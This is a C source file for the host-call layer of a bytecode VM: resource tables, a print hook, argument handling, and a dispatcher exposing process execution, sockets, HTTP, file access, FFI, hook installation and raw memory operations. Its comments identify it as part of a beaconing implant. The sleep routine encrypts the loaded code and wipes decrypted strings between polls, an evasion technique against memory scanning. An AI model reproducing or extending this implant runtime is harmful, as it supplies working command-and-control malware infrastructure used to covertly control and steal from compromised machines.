/* hostcall layer: shared plumbing, lifecycle and the host_call dispatcher */

#include "host_internal.h"

static ProcStreamEnt g_procs[MAX_PROC_ENTRIES];

int proc_alloc_slot(void) {
  for (int i = 0; i < MAX_PROC_ENTRIES; i++) {
    if (!g_procs[i].in_use) {
      memset(&g_procs[i], 0, sizeof(g_procs[i]));
      g_procs[i].in_use = 1;
      return i + 1; /* handle = index+1 */
    }
  }
  return 0;
}
ProcStreamEnt *proc_get(int handle) {
  if (handle <= 0 || handle > MAX_PROC_ENTRIES)
    return NULL;
  ProcStreamEnt *e = &g_procs[handle - 1];
  if (!e->in_use)
    return NULL;
  return e;
}
void proc_free(int handle) {
  ProcStreamEnt *e = proc_get(handle);
  if (!e)
    return;
#ifndef _WIN32
  if (e->fd > 0) {
    close(e->fd);
    e->fd = -1;
  }
#else
  if (e->hRead) {
    CloseHandle(e->hRead);
    e->hRead = NULL;
  }
  if (e->hWrite) {
    CloseHandle(e->hWrite);
    e->hWrite = NULL;
  }
  if (e->hThread) {
    CloseHandle(e->hThread);
    e->hThread = NULL;
  }
  if (e->hProcess) {
    CloseHandle(e->hProcess);
    e->hProcess = NULL;
  }
#endif
  memset(e, 0, sizeof(*e));
}

/* === Managed memory & bytes helpers === */

int host_random_int(struct VM *vm, int argc, struct Value *args) {
  if (argc != 2 || args[0].type != VAL_INT || args[1].type != VAL_INT)
    return -1;
  int64_t a = args[0].as.i;
  int64_t b = args[1].as.i;
  if (a > b) {
    int64_t tmp = a; a = b; b = tmp;
  }
  uint64_t span = (uint64_t)(b - a + 1);
  uint64_t r = rng_next(vm->host);
  int64_t v = (int64_t)(a + (r % span));
  return push_val(vm, _bc_make_int(v));
}

int host_random_f01(struct VM *vm, int argc, struct Value *args) {
  (void)args;
  if (argc != 0)
    return -1;
  uint64_t r = rng_next(vm->host) >> 11; /* 53 bits */
  double d = (double)r / (double)(1ull << 53);
  return push_val(vm, _bc_make_float(d));
}



Host *host_create(void) {
  Host *h = (Host *)calloc(1, sizeof(Host));
  platform_init();
  if (!h) return NULL;
  h->rng_state = (uint64_t)platform_time_ms();
  return h;
}
void host_destroy(Host *h) {
  if (!h)
    return;

  /* FFI cleanup (symbols then libraries) */
  for (int i = 0; i < 256; i++) {
    if (h->ffi_syms[i].in_use) {
      if (h->ffi_syms[i].name) free(h->ffi_syms[i].name);
      memset(&h->ffi_syms[i], 0, sizeof(h->ffi_syms[i]));
    }
  }
  for (int i = 0; i < 64; i++) {
    if (h->ffi_libs[i].in_use) {
      if (h->ffi_libs[i].h) syslib_close(h->ffi_libs[i].h);
      if (h->ffi_libs[i].name) free(h->ffi_libs[i].name);
      memset(&h->ffi_libs[i], 0, sizeof(h->ffi_libs[i]));
    }
  }
  memset(h->hooks, 0, sizeof(h->hooks)); /* names borrowed from ffi table */

  /* managed memory cleanup */
  for (int i = 0; i < BCVM_MAX_MEM_HANDLES; i++) {
    if (h->mem[i].in_use) {
      MemHandleEnt *e = &h->mem[i];
      if (e->blk) {
        if (--e->blk->refcount <= 0) {
          free(e->blk->data);
          free(e->blk);
        }
      }
      memset(e, 0, sizeof(*e));
    }
  }

  /* runtime argv cleanup */
  if (h->rt_argv) {
    for (int i = 0; i < h->rt_argc; i++) {
      free(h->rt_argv[i]);
    }
    free(h->rt_argv);
    h->rt_argv = NULL;
    h->rt_argc = 0;
  }
for (int i = 0; i < BCVM_MAX_SOCKETS; i++) {
    if (h->sockets[i].in_use) {
      net_close(h->sockets[i].s);
      h->sockets[i].in_use = 0;
    }
  }
  platform_shutdown();
  free(h);
}

int sock_alloc(Host *h) {
  for (int i = 0; i < BCVM_MAX_SOCKETS; i++) {
    if (!h->sockets[i].in_use) {
      h->sockets[i].in_use = 1;
      return i;
    }
  }
  return -1;
}
int sock_store(Host *h, sock_t s) {
  int idx = sock_alloc(h);
  if (idx < 0)
    return -1;
  h->sockets[idx].s = s;
  return idx;
}
int sock_get(Host *h, int idx, sock_t *out) {
  if (idx < 0 || idx >= BCVM_MAX_SOCKETS)
    return -1;
  if (!h->sockets[idx].in_use)
    return -1;
  *out = h->sockets[idx].s;
  return 0;
}
void sock_free(Host *h, int idx) {
  if (idx < 0 || idx >= BCVM_MAX_SOCKETS)
    return;
  if (h->sockets[idx].in_use) {
    net_close(h->sockets[idx].s);
    h->sockets[idx].in_use = 0;
  }
}
int ws_alloc(Host *h) {
  for (int i = 0; i < BCVM_MAX_WS; i++) {
    if (!h->ws[i].in_use) {
      h->ws[i].in_use = 1;
      return i;
    }
  }
  return -1;
}

int ws_get(Host *h, int idx, sock_t *out) {
  if (idx < 0 || idx >= BCVM_MAX_WS)
    return -1;
  if (!h->ws[idx].in_use)
    return -1;
  *out = h->ws[idx].s;
  return 0;
}

void ws_free(Host *h, int idx) {
  if (idx < 0 || idx >= BCVM_MAX_WS)
    return;
  if (h->ws[idx].in_use) {
    net_close(h->ws[idx].s);
    h->ws[idx].in_use = 0;
  }
}


int pop_args(struct VM *vm, int argc, struct Value *out) {
  if (argc > vm->sp)
    return -1;
  for (int i = argc - 1; i >= 0; i--) {
    out[i] = vm->stack[--vm->sp];
  }
  return 0;
}

int push_val(struct VM *vm, struct Value v) {
  if (vm->sp >= BCVM_MAX_STACK)
    return -1;
  vm->stack[vm->sp++] = v;
  return 0;
}

struct ProcEnt* find_proc(struct VM* vm, uint16_t proc_id) {
  if (!vm) return NULL;
  for (int i = 0; i < BCVM_MAX_PROCS; i++) {
    if (vm->procs[i].used == 1 && vm->procs[i].id == proc_id) return &vm->procs[i];
  }
  return NULL;
}

void buf_append(char** b, size_t* len, size_t* cap, const char* s, size_t slen) {
  if (!s || slen == 0) return;
  size_t need = *len + slen + 1;
  if (need > *cap) {
    size_t ncap = (*cap == 0) ? 128 : (*cap * 3) / 2;
    while (ncap < need) ncap = (ncap * 3) / 2 + 16;
    char* nb = (char*)malloc(ncap);
    if (!nb) return;
    if (*b) { memcpy(nb, *b, *len); _bc_wipe_free(*b, *cap); }
    *b = nb; *cap = ncap;
  }
  memcpy(*b + *len, s, slen);
  *len += slen;
  (*b)[*len] = '\0';
}

void buf_append_cstr(char** b, size_t* len, size_t* cap, const char* s) {
  if (!s) return;
  buf_append(b, len, cap, s, strlen(s));
}

void buf_append_bytes_hex(char** b, size_t* len, size_t* cap, const unsigned char* d, size_t n) {
  static const char* H = "0123456789abcdef";
  if (!d || n == 0) return;
  size_t need = *len + (n * 2) + 1;
  if (need > *cap) {
    size_t ncap = (*cap == 0) ? 128 : (*cap * 3) / 2;
    while (ncap < need) ncap = (ncap * 3) / 2 + 16;
    char* nb = (char*)malloc(ncap);
    if (!nb) return;
    if (*b) { memcpy(nb, *b, *len); _bc_wipe_free(*b, *cap); }
    *b = nb; *cap = ncap;
  }
  for (size_t i = 0; i < n; i++) {
    unsigned char v = d[i];
    (*b)[(*len)++] = H[(v >> 4) & 0xF];
    (*b)[(*len)++] = H[v & 0xF];
  }
  (*b)[*len] = '\0';
}

int host_print(struct VM *vm, int argc, struct Value *args) {
  /*
    PROC 2 print hook:
      - if PROC 2 is defined, print() calls PROC 2 with one argument: the
        rendered line (string). The call is fire-and-forget (return is discarded).
      - if PROC 2 is absent, print() writes to stdout.
  */
  struct ProcEnt* hook = find_proc(vm, 2);
  int use_hook = (hook != NULL) && (vm->print_hook_depth == 0);

  char* out = NULL;
  size_t out_len = 0, out_cap = 0;

  for (int i = 0; i < argc; i++) {
    if (i > 0) buf_append_cstr(&out, &out_len, &out_cap, " ");
    switch (args[i].type) {
    case VAL_STRING:
      buf_append(&out, &out_len, &out_cap, _bc_str_cstr(args[i].as.s), _bc_str_len(args[i].as.s));
      break;
    case VAL_INT: {
      char tmp[64];
      snprintf(tmp, sizeof(tmp), "%lld", (long long)args[i].as.i);
      buf_append_cstr(&out, &out_len, &out_cap, tmp);
    } break;
    case VAL_FLOAT: {
      char tmp[64];
      snprintf(tmp, sizeof(tmp), "%.9g", args[i].as.f);
      buf_append_cstr(&out, &out_len, &out_cap, tmp);
    } break;
    case VAL_BOOL:
      buf_append_cstr(&out, &out_len, &out_cap, args[i].as.b ? "true" : "false");
      break;
    case VAL_NIL:
      buf_append_cstr(&out, &out_len, &out_cap, "nil");
      break;
    case VAL_BYTES:
      /* represent bytes as hex in the hook path to keep transport safe */
      buf_append_cstr(&out, &out_len, &out_cap, "0x");
      if (args[i].as.by && args[i].as.by->data && args[i].as.by->len) {
        buf_append_bytes_hex(&out, &out_len, &out_cap, args[i].as.by->data, args[i].as.by->len);
      }
      break;
    default:
      buf_append_cstr(&out, &out_len, &out_cap, "?");
    }
  }
  buf_append_cstr(&out, &out_len, &out_cap, "\n");

  if (use_hook) {
    /* push arg and jump to PROC 2 (fire-and-forget) */
    if (vm->fp >= BCVM_MAX_FRAMES) { _bc_wipe_free(out, out_cap ? out_cap : out_len); return -1; }

    Value v = _bc_make_string(out ? out : "", out ? out_len : 0);
    _bc_wipe_free(out, out_cap ? out_cap : out_len);
    if (!vm_push(vm, v)) { value_free(&v); return -1; }

    uint32_t ret_off = (uint32_t)(vm->ip - vm->bc->code);
    struct CallFrame* fr = &vm->frames[vm->fp++];
    fr->proc_id = 2;
    fr->argc = 1;
    fr->base_sp = vm->sp - 1;
    fr->ret_off = ret_off;
    fr->caller_bc = vm->bc;
    fr->discard_ret = 1;

    vm->print_hook_depth++;
    if (hook->bc) vm_set_module(vm, hook->bc);
    vm->ip = vm->bc->code + hook->addr;
    return 0;
  }

  /* default: write to stdout */
  if (out && out_len) fwrite(out, 1, out_len, stdout);
  _bc_wipe_free(out, out_cap ? out_cap : out_len);
  return 0;
}

int host_strlen_fn(struct VM *vm, int argc, struct Value *args) {
  if (argc != 1 || args[0].type != VAL_STRING)
    return -1;
  return push_val(vm, _bc_make_int((int64_t)_bc_str_len(args[0].as.s)));
}

int host_sleep_ms(struct VM *vm, int argc, struct Value *args) {
  if (argc != 1 || (args[0].type != VAL_INT))
    return -1;
  /* Beacon quiescent point: everything decrypted for the previous job is
     dead by now, so the scratch ring and the current module's code must
     not stay cleartext while the implant sleeps between polls. */
  _bc_strings_ring_wipe();
  if (vm->bc) _bc_code_seal((Bytecode*)vm->bc);
  platform_sleep_ms((int)args[0].as.i);
  if (vm->bc) _bc_code_unseal((Bytecode*)vm->bc);
  return 0;
}

int host_time_ms(struct VM *vm, int argc, struct Value *args) {
  int64_t ms = platform_time_ms();
  return push_val(vm, _bc_make_int(ms));
}

int check_policy_process(struct VM *vm) {
  if (!vm->policy || !vm->policy->allow_process) {
    fprintf(stderr, "[policy] process execution disabled\n");
    return -1;
  }
  return 0;
}
int check_policy_network(struct VM *vm) {
  if (!vm->policy || !vm->policy->allow_network) {
    fprintf(stderr, "[policy] network disabled\n");
    return -1;
  }
  return 0;
}
void host_set_args(Host *h, int argc, const char* const* argv) {
  if (!h) return;
  if (h->rt_argv) {
    for (int i = 0; i < h->rt_argc; i++) free(h->rt_argv[i]);
    free(h->rt_argv);
    h->rt_argv = NULL;
    h->rt_argc = 0;
  }
  if (argc <= 0 || !argv) return;
  if (argc > 64) argc = 64;
  h->rt_argv = (char**)calloc((size_t)argc, sizeof(char*));
  if (!h->rt_argv) return;
  for (int i = 0; i < argc; i++) {
    h->rt_argv[i] = argv[i] ? strdup(argv[i]) : NULL;
  }
  h->rt_argc = argc;
}

// ARGC() -> int
int host_argc(struct VM *vm, int argc, struct Value *args) {
  (void)args;
  if (argc != 0) return -1;
  return push_val(vm, _bc_make_int((int64_t)vm->host->rt_argc));
}

// ARGV(i:int) -> string
int host_argv(struct VM *vm, int argc, struct Value *args) {
  if (argc != 1 || args[0].type != VAL_INT) return -1;
  int64_t i = args[0].as.i;
  if (i < 0 || i >= vm->host->rt_argc) return push_val(vm, _bc_make_string("", 0));
  const char *s = vm->host->rt_argv[i];
  if (!s) return push_val(vm, _bc_make_string("", 0));
  return push_val(vm, _bc_make_string(s, strlen(s)));
}

// ARGV_INT(i:int, default:int) -> int
int host_argv_int(struct VM *vm, int argc, struct Value *args) {
  if (argc != 2 || args[0].type != VAL_INT || args[1].type != VAL_INT) return -1;
  int64_t i = args[0].as.i;
  int64_t defv = args[1].as.i;
  if (i < 0 || i >= vm->host->rt_argc) return push_val(vm, _bc_make_int(defv));
  const char *s = vm->host->rt_argv[i];
  if (!s) return push_val(vm, _bc_make_int(defv));
  char *end = NULL;
  long long v = strtoll(s, &end, 10);
  if (!end || end == s || *end != '\0') return push_val(vm, _bc_make_int(defv));
  return push_val(vm, _bc_make_int((int64_t)v));
}

// ARGS_SET_HEX(argc:int, joined_hex:string) -> int 1 on success
// joined_hex is a whitespace-separated list of hex-encoded UTF-8 tokens.
int host_args_set_hex(struct VM *vm, int argc, struct Value *args) {
  if (argc != 2 || args[0].type != VAL_INT || args[1].type != VAL_STRING) return -1;
  int n = (int)args[0].as.i;
  if (n < 0 || n > 64) return -1;

  // free previous
  if (vm->host->rt_argv) {
    for (int i = 0; i < vm->host->rt_argc; i++) free(vm->host->rt_argv[i]);
    free(vm->host->rt_argv);
    vm->host->rt_argv = NULL;
    vm->host->rt_argc = 0;
  }

  const char *joined = _bc_str_cstr(args[1].as.s);
  // Copy joined to tokenize
 #ifdef _WIN32
  char *tmp = _strdup(joined ? joined : "");
 #else
  char *tmp = strdup(joined ? joined : "");
 #endif
  if (!tmp) return -1;
  char **outv = (char **)calloc((size_t)n, sizeof(char *));
  if (!outv) { free(tmp); return -1; }

  int idx = 0;
#ifdef _WIN32
  char *ctx = NULL;
  char *tok = strtok_s(tmp, " \t\r\n", &ctx);
  while (tok && idx < n) {
    size_t tl = strlen(tok);
    if ((tl & 1) == 0) {
      size_t bl = tl / 2;
      unsigned char *buf = (unsigned char *)malloc(bl + 1);
      if (buf) {
        for (size_t j = 0; j < bl; j++) {
          unsigned int x = 0;
          sscanf(tok + (j * 2), "%2x", &x);
          buf[j] = (unsigned char)x;
        }
        buf[bl] = 0;
        outv[idx++] = (char *)buf;
      }
    }
    tok = strtok_s(NULL, " \t\r\n", &ctx);
  }
#else
  char *save = NULL;
  for (char *tok = strtok_r(tmp, " \t\r\n", &save);
       tok && idx < n;
       tok = strtok_r(NULL, " \t\r\n", &save)) {
    size_t tl = strlen(tok);
    if ((tl & 1) != 0) { /* invalid hex */ continue; }
    size_t bl = tl / 2;
    unsigned char *buf = (unsigned char *)malloc(bl + 1);
    if (!buf) continue;
    for (size_t j = 0; j < bl; j++) {
      unsigned int x = 0;
      sscanf(tok + (j * 2), "%2x", &x);
      buf[j] = (unsigned char)x;
    }
    buf[bl] = 0;
    outv[idx++] = (char *)buf;
  }
#endif
  free(tmp);

  vm->host->rt_argc = idx;
  vm->host->rt_argv = outv;
  return push_val(vm, _bc_make_int(1));
}

int host_errstr(struct VM *vm, int argc, struct Value *args) {
  (void)vm;
  if (argc != 1 || args[0].type != VAL_INT) return -1;
  const char* s = bcvm_errstr((int)args[0].as.i);
  struct Value v = _bc_make_string(s ? s : "unknown error", strlen(s ? s : "unknown error"));
  return push_val(vm, v);
}

int host_call(Host *h, struct VM *vm, uint16_t id, uint8_t argc) {
  struct Value args[BCVM_MAX_HOSTCALL_ARGS] = {0};
  if (argc > BCVM_MAX_HOSTCALL_ARGS)
    return -1;
  if (argc && vm->sp < argc)
    return -1;
  /* Pop args */
  for (int i = argc - 1; i >= 0; i--) {
    args[i] = vm->stack[--vm->sp];
  }
  int rc = -1;
  switch (id) {
  case HOST_PRINT:
    rc = host_print(vm, argc, args);
    break;
  case HOST_STRLEN:
    rc = host_strlen_fn(vm, argc, args);
    break;
  case HOST_SLEEP_MS:
    rc = host_sleep_ms(vm, argc, args);
    break;
  case HOST_TIME_MS:
    rc = host_time_ms(vm, argc, args);
    break;
  case HOST_RANDOM_INT:
    rc = host_random_int(vm, argc, args);
    break;
  case HOST_RANDOM_F01:
    rc = host_random_f01(vm, argc, args);
    break;
  case HOST_PROC_EXEC:
    rc = host_proc_exec(vm, argc, args);
    break;
  case HOST_PROC_RUN_CAPTURE:
    rc = host_proc_run_capture(vm, argc, args);
    break;
  case HOST_PROC_RUN_STREAM_OPEN:
    rc = host_proc_run_stream_open(vm, argc, args);
    break;
  case HOST_PROC_RUN_STREAM_READ:
    rc = host_proc_run_stream_read(vm, argc, args);
    break;
  case HOST_PROC_RUN_STREAM_CLOSE:
    rc = host_proc_run_stream_close(vm, argc, args);
    break;
  case HOST_NET_CONNECT:
    rc = host_net_connect(vm, argc, args);
    break;
  case HOST_NET_CONNECT_TRY:
    rc = host_net_connect_try(vm, argc, args);
    break;
  case HOST_NET_SEND:
    rc = host_net_send(vm, argc, args);
    break;
  case HOST_NET_SEND_TRY:
    rc = host_net_send_try(vm, argc, args);
    break;
  case HOST_NET_RECV:
    rc = host_net_recv(vm, argc, args);
    break;
  case HOST_NET_RECV_TRY:
    rc = host_net_recv_try(vm, argc, args);
    break;
  case HOST_NET_CLOSE:
    rc = host_net_close(vm, argc, args);
    break;
  case HOST_NET_LISTEN:
    rc = host_net_listen(vm, argc, args);
    break;
  case HOST_NET_ACCEPT:
    rc = host_net_accept(vm, argc, args);
    break;
  case HOST_NET_POLL:
    rc = host_net_poll(vm, argc, args);
    break;
  case HOST_HTTP_REQUEST:
    rc = host_http_request(vm, argc, args);
    break;
  case HOST_PROC_IMPORT:
    rc = host_proc_import(vm, argc, args);
    break;
  case HOST_PROC_CLEAR:
    rc = host_proc_clear(vm, argc, args);
    break;
  case HOST_ERRSTR:
    rc = host_errstr(vm, argc, args);
    break;
  case HOST_WS_CONNECT:
    rc = host_ws_connect(vm, argc, args);
    break;
  case HOST_WS_SEND:
    rc = host_ws_send(vm, argc, args);
    break;
  case HOST_WS_RECV:
    rc = host_ws_recv(vm, argc, args);
    break;
  case HOST_WS_CLOSE:
    rc = host_ws_close(vm, argc, args);
    break;
  case HOST_STR_FIND:
    rc = host_str_find(vm, argc, args);
    break;
  case HOST_STR_REPLACE:
    rc = host_str_replace(vm, argc, args);
    break;
  case HOST_RE_MATCH:
    rc = host_re_match(vm, argc, args);
    break;
  case HOST_RE_REPLACE:
    rc = host_re_replace(vm, argc, args);
    break;
  case HOST_STR_CONTAINS:
    rc = host_str_contains(vm, argc, args);
    break;
  case HOST_STR_STARTSWITH:
    rc = host_str_startswith(vm, argc, args);
    break;
  case HOST_STR_ENDSWITH:
    rc = host_str_endswith(vm, argc, args);
    break;
  case HOST_STR_BETWEEN:
    rc = host_str_between(vm, argc, args);
    break;
  case HOST_FILE_READ:
    rc = host_file_read(vm, argc, args);
    break;
  case HOST_FILE_WRITE:
    rc = host_file_write(vm, argc, args);
    break;
  case HOST_FILE_CREATE:
    rc = host_file_create(vm, argc, args);
    break;
  case HOST_FILE_EXISTS:
    rc = host_file_exists(vm, argc, args);
    break;
  case HOST_FILE_STAT:
    rc = host_file_stat(vm, argc, args);
    break;
  case HOST_DISK_INFO:
    rc = host_disk_info(vm, argc, args);
    break;
  case HOST_SYS_PLATFORM:
    rc = host_sys_platform(vm, argc, args);
    break;
  case HOST_CWD:
    rc = host_cwd(vm, argc, args);
    break;
  case HOST_CHDIR:
    rc = host_chdir(vm, argc, args);
    break;
  case HOST_DIR_LIST:
    rc = host_dir_list(vm, argc, args);
    break;
  case HOST_ARGC:
    rc = host_argc(vm, argc, args);
    break;
  case HOST_ARGV:
    rc = host_argv(vm, argc, args);
    break;
  case HOST_ARGV_INT:
    rc = host_argv_int(vm, argc, args);
    break;
  case HOST_ARGS_SET_HEX:
    rc = host_args_set_hex(vm, argc, args);
    break;
  case HOST_BYTES_NEW:
    rc = host_bytes_new(vm, argc, args);
    break;
  case HOST_BYTES_LEN:
    rc = host_bytes_len(vm, argc, args);
    break;
  case HOST_BYTES_SLICE:
    rc = host_bytes_slice(vm, argc, args);
    break;
  case HOST_BYTES_RESIZE:
    rc = host_bytes_resize(vm, argc, args);
    break;
  case HOST_BYTES_FILL:
    rc = host_bytes_fill(vm, argc, args);
    break;
  case HOST_BYTES_COPY:
    rc = host_bytes_copy(vm, argc, args);
    break;
  case HOST_BYTES_CONCAT:
    rc = host_bytes_concat(vm, argc, args);
    break;
  case HOST_BYTES_TO_HEX:
    rc = host_bytes_to_hex(vm, argc, args);
    break;
  case HOST_BYTES_FROM_HEX:
    rc = host_bytes_from_hex(vm, argc, args);
    break;
  case HOST_BYTES_GET_LE:
    rc = host_bytes_get_le(vm, argc, args);
    break;
  case HOST_BYTES_SET_LE:
    rc = host_bytes_set_le(vm, argc, args);
    break;
  case HOST_BYTES_EQ:
    rc = host_bytes_eq(vm, argc, args);
    break;
  case HOST_BYTES_CMP:
    rc = host_bytes_cmp(vm, argc, args);
    break;
  case HOST_BYTES_FIND:
    rc = host_bytes_find(vm, argc, args);
    break;
  case HOST_BYTES_FIND_BYTE:
    rc = host_bytes_find_byte(vm, argc, args);
    break;
  case HOST_BYTES_XOR:
    rc = host_bytes_xor(vm, argc, args);
    break;
  case HOST_BYTES_AND:
    rc = host_bytes_and(vm, argc, args);
    break;
  case HOST_BYTES_OR:
    rc = host_bytes_or(vm, argc, args);
    break;
  case HOST_BYTES_PACK_LE:
    rc = host_bytes_pack_le(vm, argc, args);
    break;
  case HOST_BYTES_APPEND_LE:
    rc = host_bytes_append_le(vm, argc, args);
    break;
  case HOST_MEM_SCOPE_PUSH:
    rc = host_mem_scope_push(vm, argc, args);
    break;
  case HOST_MEM_SCOPE_POP:
    rc = host_mem_scope_pop(vm, argc, args);
    break;
  case HOST_MEM_NEW:
    rc = host_mem_new(vm, argc, args);
    break;
  case HOST_MEM_PIN:
    rc = host_mem_pin(vm, argc, args);
    break;
  case HOST_MEM_PIN_PERSIST:
    rc = host_mem_pin_persist(vm, argc, args);
    break;
  case HOST_MEM_UNPIN:
    rc = host_mem_unpin(vm, argc, args);
    break;
  case HOST_MEM_PTR:
    rc = host_mem_ptr(vm, argc, args);
    break;
  case HOST_MEM_SIZE:
    rc = host_mem_size(vm, argc, args);
    break;
  case HOST_MEM_SLICE:
    rc = host_mem_slice(vm, argc, args);
    break;
  case HOST_MEM_TO_BYTES:
    rc = host_mem_to_bytes(vm, argc, args);
    break;
  case HOST_MEM_READ:
    rc = host_mem_read(vm, argc, args);
    break;
  case HOST_MEM_WRITE:
    rc = host_mem_write(vm, argc, args);
    break;
  case HOST_MEM_GET_LE:
    rc = host_mem_get_le(vm, argc, args);
    break;
  case HOST_MEM_SET_LE:
    rc = host_mem_set_le(vm, argc, args);
    break;
  case HOST_MEM_PROMOTE:
    rc = host_mem_promote(vm, argc, args);
    break;
  case HOST_MEM_FILL:
    rc = host_mem_fill(vm, argc, args);
    break;
  case HOST_MEM_COPY:
    rc = host_mem_copy(vm, argc, args);
    break;
  case HOST_MEM_COMPARE:
    rc = host_mem_compare(vm, argc, args);
    break;
  case HOST_MEM_FIND_BYTE:
    rc = host_mem_find_byte(vm, argc, args);
    break;
  case HOST_STR_TO_CSTRZ:
    rc = host_str_to_cstrz(vm, argc, args);
    break;
  case HOST_BYTES_CSTRZ_TO_STR:
    rc = host_bytes_cstrz_to_str(vm, argc, args);
    break;
  case HOST_STR_TO_UTF16LEZ:
    rc = host_str_to_utf16lez(vm, argc, args);
    break;
  case HOST_BYTES_UTF16LEZ_TO_STR:
    rc = host_bytes_utf16lez_to_str(vm, argc, args);
    break;
  case HOST_STR_TO_UTF8_BYTES:
    rc = host_str_to_utf8_bytes(vm, argc, args);
    break;
  case HOST_BYTES_UTF8_TO_STR:
    rc = host_bytes_utf8_to_str(vm, argc, args);
    break;
  case HOST_FFI_IMPORT:
    rc = host_ffi_import(vm, argc, args);
    break;
  case HOST_HOOK_INSTALL:
    rc = host_hook_install(vm, argc, args);
    break;
  case HOST_HOOK_REMOVE:
    rc = host_hook_remove(vm, argc, args);
    break;
  case HOST_FFI_CALL:
    rc = host_ffi_call(vm, argc, args);
    break;
  case HOST_FFI_LAST_ERR:
    rc = host_ffi_last_err(vm, argc, args);
    break;
  case HOST_FFI_CLEAR_ERR:
    rc = host_ffi_clear_err(vm, argc, args);
    break;
  case HOST_FFI_CLOSE_LIB:
    rc = host_ffi_close_lib(vm, argc, args);
    break;
  case HOST_VM_INTROSPECT:
    rc = host_vm_introspect(vm, argc, args);
    break;
  case HOST_VM_CKPT_PUSH:
    rc = host_vm_ckpt_push(vm, argc, args);
    break;
  case HOST_VM_CKPT_COMMIT:
    rc = host_vm_ckpt_commit(vm, argc, args);
    break;
  case HOST_VM_CKPT_ROLLBACK:
    rc = host_vm_ckpt_rollback(vm, argc, args);
    break;
  case HOST_SYS_PTR_SIZE:
    rc = host_sys_ptr_size(vm, argc, args);
    break;
  case HOST_SYS_OS_NAME:
    rc = host_sys_os_name(vm, argc, args);
    break;
  }
  /* Release the argument values borrowed above - they were popped off the
     VM stack, so nobody else frees them. Without this loop every hostcall
     with a fresh string/bytes argument leaks one reference, which kills
     long-running beacons (measured ~9 values/beacon cycle in the agent). */
  for (int i = 0; i < argc; i++) {
    value_free(&args[i]);
  }
  return rc;
}
